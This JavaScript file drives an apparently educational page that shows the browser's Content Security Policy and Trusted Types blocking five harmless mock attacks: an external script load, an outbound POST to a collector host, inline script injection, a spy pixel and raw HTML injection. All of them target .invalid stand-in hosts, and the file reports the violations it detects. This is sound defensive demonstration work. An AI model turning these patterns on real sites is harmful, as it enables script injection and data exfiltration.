// Real, harmless attempts to break the rules in _headers. The browser blocks them and reports back.
// The .invalid addresses can never belong to a real server.
// Browsers may keep static assets for a day (see _headers). After changing a script, style or image,
// raise ?v= everywhere it appears (or rename the image) so nobody mixes old and new files.

// The sand and its picture are far bigger than the rest of the page. They load once everything else
// has, or as soon as someone gets close to them.
let scene = null;
const loadScene = () => scene || (scene = import('./scene.js?v=5'));
const launch = shape => loadScene().then(({ launch }) => launch(shape), () => {});

const near = new IntersectionObserver(([entry]) => {
  if (entry.isIntersecting) startScene();
}, { rootMargin: '0px 0px 50%' });
function startScene() {
  near.disconnect();
  loadScene().catch(() => {});
}
near.observe(document.getElementById('scene'));
addEventListener('load', () => (window.requestIdleCallback ?? setTimeout)(startScene));

const EVIL_SRC = 'https://stranger.invalid/evil.js';
const INLINE_CODE = 'window.escaped = true';

// Strict Trusted Types policy: permits only the two harmless test strings above so those two buttons
// still reach and demonstrate CSP script-src, while every other DOM sink on the page stays locked shut.
const demo = window.trustedTypes?.createPolicy('attack-demo', {
  createScriptURL(url) {
    if (url !== EVIL_SRC) throw new TypeError('Blocked by attack-demo policy');
    return url;
  },
  createScript(code) {
    if (code !== INLINE_CODE) throw new TypeError('Blocked by attack-demo policy');
    return code;
  },
});

const attacks = {
  stranger: {
    name: 'Load external script',
    why: 'Only same-origin scripts may load.',
    throwIt: () => launch('crate'),
    attempt() {
      const script = document.createElement('script');
      script.src = demo ? demo.createScriptURL(EVIL_SRC) : EVIL_SRC;
      document.head.append(script);
      script.remove();
    },
  },
  send: {
    name: 'Send data out',
    why: 'Outbound requests are blocked.',
    throwIt: () => launch('bottle'),
    attempt() {
      fetch('https://collector.invalid/', { method: 'POST', body: 'hello' }).catch(() => {});
    },
  },
  inject: {
    name: 'Inject inline code',
    why: 'Inline scripts never run.',
    throwIt: () => launch('coconut'),
    attempt() {
      const script = document.createElement('script');
      script.textContent = demo ? demo.createScript(INLINE_CODE) : INLINE_CODE;
      document.head.append(script);
      script.remove();
    },
  },
  pixel: {
    name: 'Plant a spy pixel',
    why: 'Only same-origin images may load.',
    throwIt: () => launch('gull'),
    attempt() {
      new Image().src = 'https://spy.invalid/pixel.gif';
    },
  },
  domxss: {
    name: 'Inject raw HTML',
    why: 'Raw strings cannot write to DOM sinks.',
    throwIt: () => launch('anchor'),
    attempt() {
      if (!window.trustedTypes) {
        clearTimeout(waiting.get('domxss'));
        waiting.delete('domxss');
        report('domxss', 'Trusted Types not enforced in this browser');
        return;
      }
      const scratch = document.createElement('div');
      try { scratch.innerHTML = '<b>injected</b>'; } catch {}
    },
  },
};

const log = document.getElementById('log');
const waiting = new Map();

function report(id, result) {
  document.getElementById('empty')?.remove();
  const row = document.createElement('li');
  for (const [tag, text] of [['b', attacks[id].name], ['span', attacks[id].why], ['code', result]]) {
    const part = document.createElement(tag);
    part.textContent = text;
    row.append(part);
  }
  log.prepend(row);
  while (log.children.length > 6) log.lastElementChild.remove();
  // Show the newest entry, even if someone has scrolled down.
  log.scrollTo({ top: 0, behavior: matchMedia('(prefers-reduced-motion: reduce)').matches ? 'auto' : 'smooth' });
}

function attackBehind({ effectiveDirective, blockedURI }) {
  if (effectiveDirective === 'connect-src') return 'send';
  if (effectiveDirective === 'img-src') return 'pixel';
  if (effectiveDirective === 'require-trusted-types-for') return 'domxss';
  if (effectiveDirective.startsWith('script-src')) return blockedURI === 'inline' ? 'inject' : 'stranger';
}

document.addEventListener('securitypolicyviolation', event => {
  const id = attackBehind(event);
  if (!waiting.has(id)) return;
  clearTimeout(waiting.get(id));
  waiting.delete(id);
  report(id, `Blocked by ${event.effectiveDirective}: ${event.blockedURI}`);
});

for (const [id, attack] of Object.entries(attacks)) {
  document.getElementById(id).addEventListener('click', () => {
    if (waiting.has(id)) return;
    attack.throwIt();
    waiting.set(id, setTimeout(() => {
      waiting.delete(id);
      report(id, id === 'inject' && window.escaped ? 'It got through!' : 'The browser reported no block');
    }, 1500));
    attack.attempt();
  });
}
